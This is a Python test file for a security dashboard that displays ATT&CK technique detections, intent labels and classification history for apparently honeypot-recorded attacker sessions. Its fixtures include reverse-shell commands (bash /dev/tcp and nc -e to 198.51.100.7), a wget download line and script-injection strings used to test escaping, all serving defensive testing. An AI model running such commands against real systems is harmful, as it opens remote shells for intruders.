"""D-426: the dashboard shows the technique detections and the fused intent (format helpers and rendered pages)."""
import importlib.util
import json
from pathlib import Path

import pytest

from dashboard import format as fmt
from dashboard.api_client import AiCoreClient

ROOT = Path(__file__).resolve().parents[2]
FIXTURES = json.loads((ROOT / "dashboard/mock/fixtures.json").read_text("utf-8"))
DEAD = "http://127.0.0.1:1"
FOUND = {"version": "cdp-detect-v1@sha256:x", "detections": [
    {"rule_id": "DET-DIS-001", "technique": "T1082", "name": "System Information Discovery", "tactic": "Discovery",
     "label": "Discovery", "severity": "low", "commands": [1]},
    {"rule_id": "DET-OTH-001", "technique": "T1059.004", "name": "Unix Shell: reverse shell", "tactic": "Command and Control",
     "label": "Other", "severity": "critical", "commands": [2, 3, 4]}],
    "labels": ["Discovery", "Other"], "unexplained_commands": [5], "highest_severity": "critical", "commands_scanned": 5}
CMDS = ["uname -a", "bash -i >& /dev/tcp/198.51.100.7/1 0>&1", "nc -e /bin/sh 198.51.100.7 2", "mkfifo /tmp/f", "frobnicate"]


def test_technique_rows_are_most_severe_first_with_their_commands():
    rows = fmt.technique_rows(FOUND, CMDS)
    assert [r["technique"] for r in rows] == ["T1059.004", "T1082"]
    assert rows[0]["kind"] == "crit" and rows[0]["examples"] == [(2, CMDS[1]), (3, CMDS[2])] and rows[0]["more"] == 1
    assert fmt.technique_rows(None, CMDS) == [] and fmt.technique_rows({"detections": []}, []) == []
    assert fmt.unexplained_rows(FOUND, CMDS) == [(5, "frobnicate")]


def test_intent_rows_say_where_each_label_comes_from():
    rows = fmt.intent_rows([{"label": "Discovery", "source": "confirmed"}, {"label": "Other", "source": "rules_only"}])
    assert rows == [{"label": "Discovery", "source": "model and rules agree", "key": "confirmed"},
                    {"label": "Other", "source": "rules only", "key": "rules_only"}]
    assert fmt.intent_rows(None) == []


def test_technique_counts_name_and_rank_the_techniques():
    d = {"technique_names": {"T1033": "System Owner/User Discovery", "T1105": "Ingress Tool Transfer"},
         "items": [{"techniques": ["T1033", "T1105"], "highest_severity": "medium"},
                   {"techniques": ["T1033"], "highest_severity": "high"}, {"techniques": [], "highest_severity": None}]}
    assert fmt.technique_counts(d) == [{"Technique": "T1033 System Owner/User Discovery", "Sessions": 2, "examples": []},
                                       {"Technique": "T1105 Ingress Tool Transfer", "Sessions": 1, "examples": []}]
    d["technique_examples"] = {"T1033": [{"session_id": "s1", "n": 2, "text": "whoami"}],
                               "T1105": [{"session_id": "s2", "n": 1, "text": "wget http://198.51.100.7/" + "a" * 80}]}
    rows = fmt.technique_counts(d)
    assert rows[0]["examples"] == [{"session_id": "s1", "n": 2, "text": "whoami", "short": "whoami"}]
    assert len(rows[1]["examples"][0]["short"]) == 60 and rows[1]["examples"][0]["short"].endswith("\u2026")
    assert fmt.severe_sessions(d) == 1 and fmt.technique_counts(None) == []


def test_mock_mode_answers_the_detections_route_with_its_limit():
    c = AiCoreClient(DEAD, mock=True)
    full, one = c.detections(), c.detections(limit=1)
    assert full["version"].startswith("cdp-detect-v1@sha256:") and len(one["items"]) == 1
    assert full["technique_names"]["T1033"] == "System Owner/User Discovery"


# ---- rendered pages (Flask lives only in the dashboard image and its test venv, D-356) --------------------------------
needs_flask = pytest.mark.skipif(importlib.util.find_spec("flask") is None,
                                 reason="Flask is installed only in the dashboard image and the dedicated test venv (D-356)")


def _web(client):
    from tests import phase16_helpers as helpers
    return helpers.signed_in(client)


def _richest_session() -> str:
    return max(FIXTURES["session"], key=lambda s: len(FIXTURES["session"][s]["detections"]["detections"]))


@needs_flask
def test_the_session_page_lists_techniques_and_the_fused_intent():
    sid = _richest_session()
    html = _web(AiCoreClient(DEAD, mock=True)).get(f"/sessions/{sid}").get_data(as_text=True)
    d = FIXTURES["session"][sid]["detections"]
    assert "Attack techniques" in html and d["version"] in html
    for det in d["detections"]:
        assert det["technique"] in html and det["name"].replace("&", "&amp;") in html
    assert "badge badge-crit" in html or all(x["severity"] in ("low", "medium") for x in d["detections"])
    assert any(w in html for w in ("model and rules agree", "rules only", "model only", "fallback and technique rules agree"))


@needs_flask
def test_the_overview_shows_the_techniques_seen():
    html = _web(AiCoreClient(DEAD, mock=True)).get("/").get_data(as_text=True)
    assert "Techniques seen" in html and "T1033 System Owner/User Discovery" in html


@needs_flask
def test_an_older_ai_core_without_detections_gives_a_note_not_a_failure():
    c = AiCoreClient(DEAD, mock=True)
    c._fixtures = {**c._fixtures, "session": {k: {kk: vv for kk, vv in v.items() if kk not in ("detections", "intent")}
                                              for k, v in c._fixtures["session"].items()}}
    del c._fixtures["detections"]
    orig = c._mock
    c._mock = lambda path, params, raw: (_ for _ in ()).throw(__import__("dashboard.api_client", fromlist=["x"]).ApiError(
        "404", 404)) if path.endswith("/detections") else orig(path, params, raw)
    web = _web(c)
    for path in ("/", f"/sessions/{_richest_session()}"):
        resp = web.get(path)
        assert resp.status_code == 200 and "needs the updated AI Core" in resp.get_data(as_text=True)


@needs_flask
def test_attacker_typed_commands_in_the_technique_table_are_escaped():
    sid = _richest_session()
    c = AiCoreClient(DEAD, mock=True)
    s = json.loads(json.dumps(c._fixtures["session"][sid]))
    first = s["detections"]["detections"][0]["commands"][0]
    s["commands"][first - 1] = "<script>alert(1)</script> wget http://x"
    c._fixtures = {**c._fixtures, "session": {**c._fixtures["session"], sid: s}}
    html = _web(c).get(f"/sessions/{sid}").get_data(as_text=True)
    assert "<script>alert(1)</script>" not in html and "&lt;script&gt;alert(1)&lt;/script&gt;" in html


# ---- D-428: classification over time, hybrid wording, overview examples ----------------------------------------------
STEPS = [{"command_count": 1, "trigger": "display", "method": "distilbert", "predicted_labels": ["Discovery"],
          "rule_labels": ["Discovery"], "created_at": "2026-12-22T21:21:20Z"},
         {"command_count": 8, "trigger": "display", "method": "distilbert", "predicted_labels": ["Discovery", "Impact"],
          "rule_labels": ["Discovery", "Other"], "created_at": "2026-12-22T21:21:37Z"},
         {"command_count": 9, "trigger": "display", "method": "distilbert", "predicted_labels": ["Discovery", "Impact"],
          "rule_labels": ["Discovery", "Other"], "created_at": "2026-12-22T21:22:20Z"},
         {"command_count": 13, "trigger": "close", "method": "distilbert", "predicted_labels": ["Discovery", "Impact"],
          "rule_labels": ["Discovery", "Other"], "created_at": "2026-12-22T21:23:37Z"}]


def test_classification_steps_group_unchanged_steps_and_mark_new_labels():
    rows = fmt.classification_steps(STEPS)
    assert [r["after"] for r in rows] == ["1 command", "8 to 13 commands"]
    assert rows[1]["why_text"] == "live update, session closed (3 classifications)"
    assert rows[0]["model"] == [("Discovery", False)] and rows[1]["model"] == [("Discovery", False), ("Impact", True)]
    assert rows[1]["rules"] == [("Discovery", False), ("Other", True)] and rows[1]["agree"] == ["Discovery"]
    assert rows[1]["time"] == "21:21:37" and rows[0]["method"] == "DistilBERT"
    fb = fmt.classification_steps([{**STEPS[0], "method": "rule_fallback"}])
    assert fb[0]["fallback"] and fb[0]["method"] == "Fallback rules (model unavailable)"
    assert len(fmt.classification_steps([{**STEPS[0], "command_count": i, "predicted_labels": [str(i)]}
                                         for i in range(100)])) == 40
    assert fmt.classification_steps(None) == []


def test_the_story_lists_each_classification_change():
    items = [i for i in fmt.session_story([], [], STEPS) if i["kind"] == "classify"]
    assert [i["text"] for i in items] == [
        "Classified after 1 command: model Discovery; technique rules Discovery",
        "Classified after 8 commands: model Discovery, Impact; technique rules Discovery, Other"]


def test_hybrid_wording_names_both_sides_and_the_fallback():
    assert fmt.hybrid_text("distilbert") == "DistilBERT + technique rules (hybrid)"
    assert fmt.hybrid_text("rule_fallback") == "Fallback rules + technique rules (model unavailable)"
    assert fmt.hybrid_text(None) == "Not classified yet"
    intent = [{"label": "Discovery", "source": "confirmed"}, {"label": "Execution", "source": "model_only"}]
    assert [r["source"] for r in fmt.intent_rows(intent, "rule_fallback")] == ["fallback and technique rules agree",
                                                                               "fallback rules only"]
    assert [r["source"] for r in fmt.intent_rows(intent, "distilbert")] == ["model and rules agree", "model only"]


@needs_flask
def test_the_session_page_shows_the_classification_over_time():
    sid = _richest_session()
    html = _web(AiCoreClient(DEAD, mock=True)).get(f"/sessions/{sid}").get_data(as_text=True)
    assert "Classification over time" in html and "technique rules" in html
    for p in FIXTURES["session"][sid]["predictions"]:
        assert "rule_labels" in p


@needs_flask
def test_the_overview_shows_example_commands_linked_to_their_session():
    html = _web(AiCoreClient(DEAD, mock=True)).get("/").get_data(as_text=True)
    ex = FIXTURES["detections"]["technique_examples"]["T1033"][0]
    assert f'href="/sessions/{ex["session_id"]}"' in html and f"<code title=\"{ex['text']}\">" in html


@needs_flask
def test_attacker_typed_example_commands_on_the_overview_are_escaped():
    c = AiCoreClient(DEAD, mock=True)
    det = json.loads(json.dumps(c._fixtures["detections"]))
    det["technique_examples"]["T1033"][0]["text"] = "<script>alert(1)</script> whoami"
    c._fixtures = {**c._fixtures, "detections": det}
    html = _web(c).get("/").get_data(as_text=True)
    assert "<script>alert(1)</script>" not in html and "&lt;script&gt;alert(1)&lt;/script&gt;" in html
